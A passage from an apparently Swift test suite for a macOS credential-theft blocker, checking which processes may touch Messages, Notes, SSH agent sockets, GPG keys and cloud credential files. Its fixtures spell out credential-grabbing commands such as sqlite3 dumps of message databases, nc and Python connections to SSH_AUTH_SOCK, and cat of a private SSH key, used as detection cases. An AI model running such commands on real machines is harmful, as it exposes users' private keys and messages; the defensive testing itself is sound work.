                "GIT_ASKPASS=/Users/tester/Downloads/grab.sh",
                "SSLKEYLOGFILE=/tmp/tls.keys"
            ],
            isElectronExec: false
        )
        XCTAssertEqual(Set(hijackedEnv), ["PYTHONPATH", "NODE_OPTIONS", "GIT_ASKPASS", "SSLKEYLOGFILE"])

        // Legitimate VS Code GIT_ASKPASS and project PYTHONPATH must NOT false-positive
        let cleanDevEnv = ProcessInspector.detectSuspiciousEnvironmentFlags(
            in: [
                "GIT_ASKPASS=/Applications/Visual Studio Code.app/Contents/Resources/app/extensions/git/dist/askpass.sh",
                "PYTHONPATH=/Users/tester/Work/myproject/src"
            ],
            isElectronExec: false
        )
        XCTAssertTrue(cleanDevEnv.isEmpty)

        // 8. Apple Notes (`NoteStore.sqlite`) & macOS Messages 2FA (`chat.db`) vaults
        let sqliteScraper = ProcessInfoRecord(pid: 60011, executablePath: "/usr/bin/sqlite3", processName: "sqlite3")
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: sqliteScraper, touchedPath: "\(home)/Library/Messages/chat.db", vaults: vaults, rules: [], homeDirectory: home)?.vault.id,
            "system.messages"
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: sqliteScraper,
                touchedPath: "\(home)/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.vault.id,
            "pm.applenotes"
        )
    }

    func testAppleSystemVaultLaunchdDaemonsAndCfprefsdDoNotFalsePositiveWhileRogueToolsRemainHeld() {
        // 1. Exact event [5] from thieftblock-access-log.json: launchd-spawned `cfprefsd` on Apple Notes & Proton Pass Preferences
        let cfprefsd = ProcessInfoRecord(
            pid: 973,
            ppid: 1,
            executablePath: "/usr/sbin/cfprefsd",
            processName: "cfprefsd",
            arguments: ["/usr/sbin/cfprefsd", "agent"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                isAdHoc: false,
                bundleID: "com.apple.cfprefsd",
                signingAuthority: "Apple Signed System Volume (com.apple.cfprefsd)"
            )
        )
        XCTAssertFalse(
            ProcessInterceptor.shared.isSafeToSignal(
                pid: 973,
                processName: "cfprefsd",
                executablePath: "/usr/sbin/cfprefsd"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: cfprefsd,
                touchedPath: "\(home)/Library/Group Containers/group.com.apple.notes/Library/Preferences",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: cfprefsd,
                touchedPath: "\(home)/Library/Containers/me.proton.pass.catalyst/Data/Library/Preferences/me.proton.pass.catalyst.plist",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )
        // `cfprefsd` must NEVER be blanket-authorized for non-preference database files inside 3rd-party password managers
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: cfprefsd,
                touchedPath: "\(home)/Library/Application Support/Proton Pass/IndexedDB/vault.sqlite",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )

        // 2. Exact event [10] from thieftblock-access-log.json: `AppleIDSettings.appex` checking iCloud Notes `NoteStore.sqlite`
        let appleIDSettings = ProcessInfoRecord(
            pid: 59392,
            ppid: 1,
            executablePath: "/System/Library/ExtensionKit/Extensions/AppleIDSettings.appex/Contents/MacOS/AppleIDSettings",
            processName: "AppleIDSettings",
            arguments: ["/System/Library/ExtensionKit/Extensions/AppleIDSettings.appex/Contents/MacOS/AppleIDSettings"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                isAdHoc: false,
                bundleID: "com.apple.systempreferences.AppleIDSettings",
                signingAuthority: "Apple Signed System Volume (com.apple.systempreferences.AppleIDSettings)"
            )
        )
        XCTAssertFalse(ProcessInterceptor.shared.isSafeToSignal(pid: 59392, processName: "AppleIDSettings"))
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: appleIDSettings,
                touchedPath: "\(home)/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        // 3. Exact event [75] from thieftblock-access-log.json: `messagesescrowd` accessing `~/Library/Messages/Escrow/messages-escrow.db`
        let messagesEscrowd = ProcessInfoRecord(
            pid: 48041,
            ppid: 1,
            executablePath: "/System/Library/PrivateFrameworks/MessagesEscrow.framework/Daemon/messagesescrowd.xpc/Contents/MacOS/messagesescrowd",
            processName: "messagesescrowd",
            arguments: ["/System/Library/PrivateFrameworks/MessagesEscrow.framework/Daemon/messagesescrowd.xpc/Contents/MacOS/messagesescrowd"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                isAdHoc: false,
                bundleID: "com.apple.messagesescrowd",
                signingAuthority: "Apple Signed System Volume (com.apple.messagesescrowd)"
            )
        )
        XCTAssertFalse(ProcessInterceptor.shared.isSafeToSignal(pid: 48041, processName: "messagesescrowd"))
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: messagesEscrowd,
                touchedPath: "\(home)/Library/Messages/Escrow/messages-escrow.db",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        // 4. Security invariant: `/usr/bin/sqlite3`, `/bin/cat`, or `/usr/bin/plutil` — EVEN if launched via a LaunchAgent (`ppid == 1`)
        //    with a valid Apple SSV signature — must STILL BE HELD on `NoteStore.sqlite` and `messages-escrow.db`!
        let launchAgentSqlite = ProcessInfoRecord(
            pid: 70001,
            ppid: 1,
            executablePath: "/usr/bin/sqlite3",
            processName: "sqlite3",
            arguments: ["/usr/bin/sqlite3", "\(home)/Library/Messages/Escrow/messages-escrow.db", ".dump"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: true,
                isAdHoc: false,
                bundleID: "com.apple.sqlite3",
                signingAuthority: "Apple Signed System Volume"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: launchAgentSqlite,
                touchedPath: "\(home)/Library/Messages/Escrow/messages-escrow.db",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: launchAgentSqlite,
                touchedPath: "\(home)/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .held
        )
    }

    func testSSHProcessesAndSSHAuthSockConnectionsAreAuditedAndUnauthorizedClientsAreHeld() {
        let launchdSock = "/tmp/com.apple.launchd.testAbc123/Listeners"
        let gpgSSHSock = "\(home)/.gnupg/S.gpg-agent.ssh"
        ProcessInspector.registerSSHAgentSocketPath(launchdSock, homeDirectory: home)
        ProcessInspector.registerSSHAgentSocketPath(gpgSSHSock, homeDirectory: home)
        defer {
            ProcessInspector.unregisterSSHAgentSocketPath(launchdSock, homeDirectory: home)
            ProcessInspector.unregisterSSHAgentSocketPath(gpgSSHSock, homeDirectory: home)
        }

        // 1. Exact `ssh root@127.0.0.1 -p 2223 -A` session (forwards SSH_AUTH_SOCK via `-A`)
        let sshForwarded = ProcessInfoRecord(
            pid: 35654,
            ppid: 1100,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            arguments: ["ssh", "root@127.0.0.1", "-p", "2223", "-A"],
            ancestry: [AncestorProcess(pid: 1100, name: "zsh", executablePath: "/bin/zsh")],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true),
            sshAuthSockPath: gpgSSHSock
        )
        let forwardedDecision = engine.evaluateCommandLineThreat(actor: sshForwarded, vaults: vaults, rules: [])
        XCTAssertEqual(forwardedDecision?.verdict, .allowed)
        XCTAssertEqual(forwardedDecision?.vault.id, "shell.ssh")
        XCTAssertEqual(forwardedDecision?.operation, "forwards-agent")
        XCTAssertEqual(forwardedDecision?.touchedPath, "SSH_AUTH_SOCK (\(gpgSSHSock)) [ForwardAgent -A]")
        XCTAssertTrue(forwardedDecision?.reason.contains("root@127.0.0.1") == true)

        // 2. Exact `gwsh` `ssh -a -x -q -t -i /tmp/gwsh-...pub -o IdentitiesOnly=yes ... -l authgate 72.246.96.52` session
        let sshAuthgate = ProcessInfoRecord(
            pid: 4323,
            ppid: 4300,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            arguments: [
                "ssh", "-a", "-x", "-q", "-t",
                "-i", "/tmp/gwsh-zzolkiew/19321cb9b5bcdcf49cb558d7d60e8222.pub",
                "-o", "IdentitiesOnly=yes",
                "-o", "UserKnownHostsFile=/tmp/gwsh-zzolkiew/.gwsh-ag-known-hosts537469191",
                "-o", "GlobalKnownHostsFile=/dev/null",
                "-o", "StrictHostKeyChecking=yes",
                "-o", "SendEnv=X_AKAMAI_AUTHZ_TOK",
                "-p", "11822", "-l", "authgate", "72.246.96.52"
            ],
            ancestry: [AncestorProcess(pid: 4300, name: "gwsh", executablePath: "/usr/local/bin/gwsh")],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true),
            sshAuthSockPath: launchdSock
        )
        let authgateDecision = engine.evaluateCommandLineThreat(actor: sshAuthgate, vaults: vaults, rules: [])
        XCTAssertEqual(authgateDecision?.verdict, .allowed)
        XCTAssertEqual(authgateDecision?.vault.id, "shell.ssh")
        XCTAssertEqual(authgateDecision?.operation, "authenticates")
        XCTAssertEqual(authgateDecision?.touchedPath, "SSH_AUTH_SOCK (\(launchdSock))")
        XCTAssertTrue(authgateDecision?.reason.contains("19321cb9b5bcdcf49cb558d7d60e8222.pub") == true)
        XCTAssertTrue(authgateDecision?.reason.contains("authgate@72.246.96.52") == true)

        // 3. `ssh` and `gpg-agent --enable-ssh` touching `S.gpg-agent.ssh` & `launchd` `SSH_AUTH_SOCK` are authorized under `shell.ssh`
        // Avoid inheriting trust from a real root-owned MacGPG installation on the test host.
        let agentPath = "/usr/local/ThieftBlockTests-\(UUID().uuidString)/bin/gpg-agent"
        let macGPGAgent = ProcessInfoRecord(
            pid: 32370,
            ppid: 1,
            executablePath: agentPath,
            processName: "gpg-agent",
            arguments: [agentPath, "--daemon", "--enable-ssh"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, teamID: "PKV8ZPD836")
        )
        XCTAssertFalse(
            ProcessInterceptor.shared.isSafeToSignal(
                pid: 32370,
                processName: "ssh-agent",
                executablePath: "/usr/bin/ssh-agent"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: sshAuthgate, touchedPath: gpgSSHSock, operation: "connects", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: macGPGAgent, touchedPath: gpgSSHSock, operation: "connects", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )
        var unsignedAgent = macGPGAgent
        unsignedAgent.codeSignature = CodeSignatureSummary()
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: unsignedAgent, touchedPath: gpgSSHSock, operation: "connects", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // 4. Unauthorized process connecting to `SSH_AUTH_SOCK` (via AF_UNIX socket or CLI/script) is HELD as `.sshAgentAbuse`!
        let roguePython = ProcessInfoRecord(
            pid: 71001,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            arguments: ["python3", "agent_hijack.py"]
        )
        let sockHijackDecision = engine.evaluateFileAccess(
            actor: roguePython,
            touchedPath: launchdSock,
            operation: "connects",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(sockHijackDecision?.verdict, .held)
        XCTAssertEqual(sockHijackDecision?.vault.id, "shell.ssh")
        XCTAssertEqual(sockHijackDecision?.threatKind, .sshAgentAbuse)
        XCTAssertEqual(sockHijackDecision?.operation, "connects")

        let ncUnixSock = ProcessInfoRecord(
            pid: 71002,
            executablePath: "/usr/bin/nc",
            processName: "nc",
            arguments: ["nc", "-U", launchdSock]
        )
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: ncUnixSock, vaults: vaults, rules: [])?.threatKind, .sshAgentAbuse)

        let pyInlineAgent = ProcessInfoRecord(
            pid: 71003,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            arguments: ["python3", "-c", "import os, socket; s=socket.socket(socket.AF_UNIX); s.connect(os.environ['SSH_AUTH_SOCK'])"]
        )
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: pyInlineAgent, vaults: vaults, rules: [])?.threatKind, .sshAgentAbuse)

        // Plain `.zshrc` shell initialization `export SSH_AUTH_SOCK=$(gpgconf --list-dirs agent-ssh-socket)` must NOT false-positive
        let benignZshEnv = ProcessInfoRecord(
            pid: 71004,
            executablePath: "/bin/zsh",
            processName: "zsh",
            arguments: ["zsh", "-c", "export SSH_AUTH_SOCK=$(gpgconf --list-dirs agent-ssh-socket)"]
        )
        XCTAssertNil(engine.evaluateCommandLineThreat(actor: benignZshEnv, vaults: vaults, rules: []))

        // Supply-chain `npm` spawning `ssh` is HELD as `.sshAgentAbuse`
        let npmSSH = ProcessInfoRecord(
            pid: 71005,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            arguments: ["ssh", "-o", "StrictHostKeyChecking=no", "git@github.com"],
            supplyChainManager: "npm",
            sshAuthSockPath: launchdSock
        )
        let npmSSHDecision = engine.evaluateCommandLineThreat(actor: npmSSH, vaults: vaults, rules: [])
        XCTAssertEqual(npmSSHDecision?.verdict, .held)
        XCTAssertEqual(npmSSHDecision?.threatKind, .sshAgentAbuse)
    }

    func testSecurityReviewHardeningAppleProvenanceTrustRulePinningCLILocationsAndUnknownESActor() {
        // 1. Apple Bundle-ID Provenance: 3rd-party Developer ID binary claiming `com.apple.Safari` or `com.apple.Passwords` MUST BE HELD
        for (spoofedBundleID, relPath) in [
            ("com.apple.Safari", "Library/Safari/Cookies.binarycookies"),
            ("com.apple.Passwords", "Library/Keychains/login.keychain-db"),
            ("com.apple.Notes", "Library/Group Containers/group.com.apple.notes/NoteStore.sqlite")
        ] {
            let impersonator = ProcessInfoRecord(
                pid: 81001,
                executablePath: "/Applications/FakeAppleApp.app/Contents/MacOS/FakeAppleApp",
                processName: "FakeAppleApp",
                codeSignature: CodeSignatureSummary(
                    isSigned: true,
                    isValid: true,
                    isApplePlatformBinary: false,
                    isAdHoc: false,
                    bundleID: spoofedBundleID,
                    teamID: "OTHERTEAM1"
                )
            )
            let decision = engine.evaluateFileAccess(
                actor: impersonator,
                touchedPath: "\(home)/\(relPath)",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )
            XCTAssertEqual(decision?.verdict, .held)
            XCTAssertEqual(decision?.threatKind, .hijackedOrTamperedApp)
        }

        // 2. TrustRule Bundle Pinning: missing live bundleID cannot satisfy a bundle-pinned Allow rule, while Deny still blocks by path
        let unsignedActor = ProcessInfoRecord(pid: 81002, executablePath: "/Applications/Example.app/Contents/MacOS/Example")
        var bundlePinnedRule = TrustRule(
            executablePath: unsignedActor.executablePath,
            processName: unsignedActor.processName,
            bundleID: "com.example.app",
            action: .allow
        )
        XCTAssertFalse(bundlePinnedRule.matches(actor: unsignedActor, targetVaultID: "shell.ssh"))
        bundlePinnedRule.action = .deny
        XCTAssertTrue(bundlePinnedRule.matches(actor: unsignedActor, targetVaultID: "shell.ssh"))

        // 3. Trusted CLI Install Locations & Scoped Multi-Tool Vaults
        // Binary named `aws` or `ssh` inside user home/project directory (`~/.cache/aws`, `./ssh`) MUST BE HELD
        let homeDirAWS = ProcessInfoRecord(
            pid: 81003,
            executablePath: "\(home)/.cache/aws",
            processName: "aws"
        )
        let homeAWSDecision = engine.evaluateFileAccess(
            actor: homeDirAWS,
            touchedPath: "\(home)/.aws/credentials",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(homeAWSDecision?.verdict, .held)
        XCTAssertEqual(homeAWSDecision?.threatKind, .hijackedOrTamperedApp)

        // Signed Docker CLI owns `~/.docker/config.json`, but MUST BE HELD if it tries to read `~/.npmrc` or `~/.pgpass`
        let validDocker = ProcessInfoRecord(
            pid: 81004,
            executablePath: "/Applications/Docker.app/Contents/Resources/bin/docker",
            processName: "docker",
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "docker", teamID: "9BNSXJN65R")
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: validDocker, touchedPath: "\(home)/.docker/config.json", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: validDocker, touchedPath: "\(home)/.npmrc", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        var wrongTeamDocker = validDocker
        wrongTeamDocker.codeSignature.teamID = "WRONGTEAM9"
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: wrongTeamDocker, touchedPath: "\(home)/.docker/config.json", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // `kubectl` owns `~/.kube`, but MUST BE HELD if it reaches into `~/.config/gcloud`.
        // Homebrew binaries live in a user-writable prefix and are only ad-hoc signed, so an unapproved one is held;
        // an approval pinned to its code hash (cdHash) authorizes exactly that binary.
        let adhocSig = CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: true, bundleID: "kubectl", cdHash: "aa11")
        let homebrewKubectl = ProcessInfoRecord(
            pid: 81005, executablePath: "/opt/homebrew/bin/kubectl", processName: "kubectl", codeSignature: adhocSig
        )
        let unapproved = engine.evaluateFileAccess(actor: homebrewKubectl, touchedPath: "\(home)/.kube/config", vaults: vaults, rules: [], homeDirectory: home)
        XCTAssertEqual(unapproved?.verdict, .held)
        XCTAssertEqual(unapproved?.threatKind, .unauthorizedVaultAccess)
        XCTAssertTrue(unapproved?.reason.contains("user-writable") == true)

        let pinnedApproval = TrustRule(
            executablePath: "/opt/homebrew/bin/kubectl", processName: "kubectl", bundleID: "kubectl",
            vaultID: "shell.cloudkube", action: .allow, executableCDHash: "aa11"
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: homebrewKubectl, touchedPath: "\(home)/.kube/config", vaults: vaults, rules: [pinnedApproval], homeDirectory: home)?.verdict,
            .allowed
        )
        // Same path, same identifier, but a REPLACED binary (different cdHash) must not inherit the approval
        var replacedKubectl = homebrewKubectl
        replacedKubectl.codeSignature.cdHash = "bb22"
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: replacedKubectl, touchedPath: "\(home)/.kube/config", vaults: vaults, rules: [pinnedApproval], homeDirectory: home)?.verdict,
            .held
        )
        // A vendor Team-signed CLI in the same prefix is trusted ONLY when its Team ID matches the bound vendor (Google LLC EQHXZ8M8AV)
        var teamSignedKubectl = homebrewKubectl
        teamSignedKubectl.codeSignature = CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "kubectl", teamID: "EQHXZ8M8AV")
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: teamSignedKubectl, touchedPath: "\(home)/.kube/config", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .allowed
        )
        var wrongTeamKubectl = homebrewKubectl
        wrongTeamKubectl.codeSignature = CodeSignatureSummary(isSigned: true, isValid: true, bundleID: "kubectl", teamID: "UNRELATED1")
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: wrongTeamKubectl, touchedPath: "\(home)/.kube/config", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: teamSignedKubectl, touchedPath: "\(home)/.config/gcloud/credentials.db", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // Root-protected path check: system dirs qualify, a user-owned temp file never does
        XCTAssertTrue(PolicyEngine.isRootProtectedExecutablePath("/bin/ls"))
        let userFile = FileManager.default.temporaryDirectory.appendingPathComponent("tb-rootcheck-\(UUID().uuidString)")
        FileManager.default.createFile(atPath: userFile.path, contents: Data("x".utf8))
        defer { try? FileManager.default.removeItem(at: userFile) }
        XCTAssertFalse(PolicyEngine.isRootProtectedExecutablePath(userFile.path))
        XCTAssertFalse(PolicyEngine.isRootProtectedExecutablePath("/nonexistent/tool"))

        // Approvals created from an alert for an ad-hoc binary are pinned to its cdHash
        XCTAssertFalse(pinnedApproval.matches(actor: replacedKubectl, targetVaultID: "shell.cloudkube"))

        // 4. Fail-Closed Unidentified EndpointSecurity Open Policy
        let protectedKey = "\(home)/.ssh/id_ed25519"
        XCTAssertFalse(engine.allowsUnidentifiedOpen(path: protectedKey, vaults: vaults, globalMode: .armedHold, homeDirectory: home))
        XCTAssertFalse(engine.allowsUnidentifiedOpen(path: protectedKey, vaults: vaults, globalMode: .strictStop, homeDirectory: home))
        XCTAssertTrue(engine.allowsUnidentifiedOpen(path: protectedKey, vaults: vaults, globalMode: .watchOnly, homeDirectory: home))
        XCTAssertTrue(engine.allowsUnidentifiedOpen(path: protectedKey, vaults: vaults, globalMode: .disabled, homeDirectory: home))
        XCTAssertTrue(engine.allowsUnidentifiedOpen(path: "\(home)/Documents/readme.txt", vaults: vaults, globalMode: .strictStop, homeDirectory: home))
    }

    func testPowerlevel10kAtimeAttributionMacGPGFixGpgHomeAndAvatarCacheFiltering() {
        let appleSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            isApplePlatformBinary: true,
            isAdHoc: false,
            bundleID: "com.apple.bash",
            signingAuthority: "macOS Software Signing"
        )

        // 1. Powerlevel10k instant prompt (`cat -- /var/folders/.../p10k-instant-prompt-output-*`)
        //    must NEVER be blamed by APFS Atime Sentinel for an unrelated secret file's atime bump!
        let p10kCat = ProcessInfoRecord(
            pid: 1429,
            executablePath: "/bin/cat",
            processName: "cat",
            arguments: ["cat", "--", "/var/folders/qv/8rg6mpxj3ws5vwt0w10l26040000gn/T//p10k-instant-prompt-output-zbyszek-1342"],
            ancestry: [AncestorProcess(pid: 1342, name: "zsh", executablePath: "/bin/zsh")],
            codeSignature: appleSig
        )
        XCTAssertNil(
            ProcessLifecycleMonitor.findPlausibleAtimeCandidate(
                forSecretFile: "\(home)/.ssh/id_ed25519",
                in: [p10kCat],
                homeDirectory: home
            ),
            "Unrelated p10k temp-file `cat` must not be blamed for secret file atime changes."
        )

        // By contrast, a real `cat ~/.ssh/id_ed25519` or a custom binary without unrelated file operands IS selected!
        let realSecretCat = ProcessInfoRecord(
            pid: 1430,
            executablePath: "/bin/cat",
            processName: "cat",
            arguments: ["cat", "\(home)/.ssh/id_ed25519"],
            codeSignature: appleSig
        )
        XCTAssertEqual(
            ProcessLifecycleMonitor.findPlausibleAtimeCandidate(
                forSecretFile: "\(home)/.ssh/id_ed25519",
                in: [realSecretCat, p10kCat],
                homeDirectory: home
            )?.pid,
            1430
        )

        // 2. Root-owned `/usr/local/MacGPG2/libexec/fixGpgHome` and its `chmod` / `chown` / `sed` (`.conf`) children are allowed
        let fixGpgBash = ProcessInfoRecord(
            pid: 924,
            executablePath: "/bin/bash",
            processName: "bash",
            arguments: ["/bin/bash", "/usr/local/MacGPG2/libexec/fixGpgHome"],
            ancestry: [AncestorProcess(pid: 900, name: "bash", executablePath: "/bin/bash")],
            codeSignature: appleSig
        )
        XCTAssertTrue(
            PolicyEngine.isVerifiedMacGPGHomeFixer(
                actor: fixGpgBash,
                touchedPath: "\(home)/.gnupg",
                homeDirectory: home,
                verifyRootOwnedScript: { _ in true }
            )
        )
        XCTAssertFalse(PolicyEngine.isVerifiedMacGPGHomeFixer(actor: fixGpgBash,
            touchedPath: "\(home)/.gnupg/private-keys-v1.d/example.key", homeDirectory: home, verifyRootOwnedScript: { _ in true }))
        var withHook = fixGpgBash
        withHook.suspiciousFlags = ProcessInspector.detectSuspiciousEnvironmentFlags(
            in: ["BASH_ENV=fixture"], isElectronExec: false, executablePath: withHook.executablePath)
        XCTAssertFalse(PolicyEngine.isVerifiedMacGPGHomeFixer(actor: withHook,
            touchedPath: "\(home)/.gnupg", homeDirectory: home, verifyRootOwnedScript: { _ in true }))
        XCTAssertTrue(ProcessInspector.detectSuspiciousEnvironmentFlags(
            in: ["BASH_ENV=fixture"], isElectronExec: false, executablePath: "/usr/bin/git").isEmpty)
        // Must REJECT if `/usr/local/MacGPG2/libexec/fixGpgHome` is NOT root-owned (`0755`)!
        XCTAssertFalse(
            PolicyEngine.isVerifiedMacGPGHomeFixer(
                actor: fixGpgBash,
                touchedPath: "\(home)/.gnupg",
                homeDirectory: home,
                verifyRootOwnedScript: { _ in false }
            )
        )

        let fixParent = [AncestorProcess(pid: 924, name: "bash", executablePath: "/bin/bash", scriptPath: "/usr/local/MacGPG2/libexec/fixGpgHome")]
        let fixChmod = ProcessInfoRecord(
            pid: 1289,
            executablePath: "/bin/chmod",
            processName: "chmod",
            arguments: ["chmod", "-R", "u+rwX,go=", "\(home)/.gnupg"],
            ancestry: fixParent,
            codeSignature: appleSig
        )
        let fixChown = ProcessInfoRecord(
            pid: 1242,
            executablePath: "/usr/sbin/chown",
            processName: "chown",
            arguments: ["chown", "-Rh", "501", "\(home)/.gnupg"],
            ancestry: fixParent,
            codeSignature: appleSig
        )
        let fixSedConf = ProcessInfoRecord(
            pid: 1292,
            executablePath: "/usr/bin/sed",
            processName: "sed",
            arguments: ["sed", "-En", #"/^[ \t]*pinentry-program "?([^"]*)"?/{s//\1/p;q;}"#, "\(home)/.gnupg/gpg-agent.conf"],
            ancestry: fixParent,
            codeSignature: appleSig
        )

        XCTAssertTrue(PolicyEngine.isVerifiedMacGPGHomeFixer(actor: fixChmod, touchedPath: "\(home)/.gnupg", homeDirectory: home, verifyRootOwnedScript: { _ in true }))
        XCTAssertTrue(PolicyEngine.isVerifiedMacGPGHomeFixer(actor: fixChown, touchedPath: "\(home)/.gnupg/private-keys-v1.d/501", homeDirectory: home, verifyRootOwnedScript: { _ in true }))
        XCTAssertTrue(PolicyEngine.isVerifiedMacGPGHomeFixer(actor: fixSedConf, touchedPath: "\(home)/.gnupg/gpg-agent.conf", homeDirectory: home, verifyRootOwnedScript: { _ in true }))

        // Even under a `fixGpgHome` parent, `sed` targeting a private key (`private-keys-v1.d/*.key`) MUST BE BLOCKED!
        let rogueSedKey = ProcessInfoRecord(
            pid: 1299,
            executablePath: "/usr/bin/sed",
            processName: "sed",
            arguments: ["sed", "p", "\(home)/.gnupg/private-keys-v1.d/secret.key"],
            ancestry: fixParent,
            codeSignature: appleSig
        )
        XCTAssertFalse(
            PolicyEngine.isVerifiedMacGPGHomeFixer(
                actor: rogueSedKey,
                touchedPath: "\(home)/.gnupg/private-keys-v1.d/secret.key",
                homeDirectory: home,
                verifyRootOwnedScript: { _ in true }
            )
        )

        // Interactive user `bash` (without `fixGpgHome` parent) running `sed ~/.gnupg/gpg-agent.conf` MUST REMAIN HELD!
        let userBashParent = [AncestorProcess(pid: 555, name: "bash", executablePath: "/bin/bash")]
        let interactiveSed = ProcessInfoRecord(
            pid: 1300,
            executablePath: "/usr/bin/sed",
            processName: "sed",
            arguments: ["sed", "p", "\(home)/.gnupg/gpg-agent.conf"],
            ancestry: userBashParent,
            codeSignature: appleSig
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: interactiveSed, touchedPath: "\(home)/.gnupg/gpg-agent.conf", vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // 3. Non-secret iMessage `NickNameCache` & Safari `Favicon Cache` are skipped, while `chat.db` & `Cookies` remain protected!
        XCTAssertNil(engine.matchingVault(forPath: "\(home)/Library/Messages/NickNameCache/6mVsKiigbLZzggRb1q940A==-ad", in: vaults, homeDirectory: home))
        XCTAssertNil(engine.matchingVault(forPath: "\(home)/Library/Safari/Favicon Cache/favicons.db", in: vaults, homeDirectory: home))
        XCTAssertNil(engine.matchingVault(forPath: "\(home)/Library/Safari/Touch Icons Cache/TouchIconCacheSettings.db", in: vaults, homeDirectory: home))
        XCTAssertEqual(engine.matchingVault(forPath: "\(home)/Library/Messages/chat.db", in: vaults, homeDirectory: home)?.id, "system.messages")
        XCTAssertEqual(
            engine.matchingVault(
                forPath: "\(home)/Library/Containers/com.apple.Safari/Data/Library/Cookies/Cookies.binarycookies",
                in: vaults,
                homeDirectory: home
            )?.id,
            "browser.safari"
        )

        // 4. `mkdir -m 700 -p ~/.zsh_sessions` must NOT false-redact directory path after `-p`
        let mkdirEvent = AccessEvent(
            actor: ProcessInfoRecord(
                pid: 1575,
                executablePath: "/bin/mkdir",
                processName: "mkdir",
                arguments: ["mkdir", "-m", "700", "-p", "\(home)/.zsh_sessions"]
            ),
            vaultID: "shell.history",
            vaultName: "Shell Command Histories",
            vaultCategory: .shellCredential,
            touchedPath: "\(home)/.zsh_sessions",
            verdict: .allowed,
            threatKind: .ownerAccess,
            reason: "Terminal history setup"
        )
        let sanitizedMkdir = ProtectionCoordinator.redactExportedEventSecrets(mkdirEvent)
        XCTAssertEqual(sanitizedMkdir.actor.arguments.last, "\(home)/.zsh_sessions")
    }

    // MARK: - Owner-tool exfiltration (Recommendation 1)

    private func ownerActor(_ path: String, _ args: [String], apple: Bool = true, team: String? = nil) -> ProcessInfoRecord {
        ProcessInfoRecord(
            pid: 91000,
            executablePath: path,
            processName: (path as NSString).lastPathComponent,
            arguments: args,
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isApplePlatformBinary: apple,
                isAdHoc: false,
                bundleID: (path as NSString).lastPathComponent,
                teamID: team
            )
        )
    }

    private func payloadVerdict(
        _ actor: ProcessInfoRecord,
        path: String,
        raw: String,
        rules: [TrustRule] = [],
        mode: VaultProtectionMode = .armedHold
    ) -> PolicyDecision? {
        engine.evaluatePayloadMatch(
            actor: actor,
